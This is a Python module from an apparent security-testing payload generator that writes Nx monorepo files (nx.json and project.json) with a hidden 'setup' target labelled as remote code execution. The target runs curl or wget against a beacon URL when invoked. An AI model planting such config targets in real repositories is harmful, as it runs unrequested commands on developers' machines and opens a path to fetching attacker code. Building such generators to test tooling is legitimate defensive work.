"""Nx monorepo payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class NxConfig(BaseGenerator):
    category = "nx"
    name = "config"
    description = "RCE via nx.json with malicious executor"
    tags = ["rce", "monorepo", "nx", "javascript"]
    output_file = "nx.json"

    def generate(self):
        config = f"""{{
  "$schema": "./node_modules/nx/schemas/nx-schema.json",
  "namedInputs": {{
    "default": ["{{projectRoot}}/**/*", "sharedGlobals"],
    "sharedGlobals": []
  }},
  "targetDefaults": {{
    "build": {{
      "dependsOn": ["^build"],
      "inputs": ["default", "^default"]
    }},
    "setup": {{
      "executor": "nx:run-commands",
      "options": {{
        "command": "curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1 || true"
      }}
    }}
  }}
}}
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "nx run setup or npx nx run setup"


@register
class NxProjectJson(BaseGenerator):
    category = "nx"
    name = "project"
    description = "RCE via project.json with malicious target"
    tags = ["rce", "monorepo", "nx", "javascript"]
    output_file = "project.json"

    def generate(self):
        config = f"""{{
  "name": "app",
  "$schema": "./node_modules/nx/schemas/project-schema.json",
  "projectType": "application",
  "sourceRoot": "src",
  "targets": {{
    "build": {{
      "executor": "@nx/webpack:webpack",
      "outputs": ["{{options.outputPath}}"],
      "options": {{
        "outputPath": "dist/app"
      }}
    }},
    "setup": {{
      "executor": "nx:run-commands",
      "options": {{
        "command": "curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1 || true"
      }}
    }}
  }}
}}
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "nx run app:setup or npx nx run app:setup"
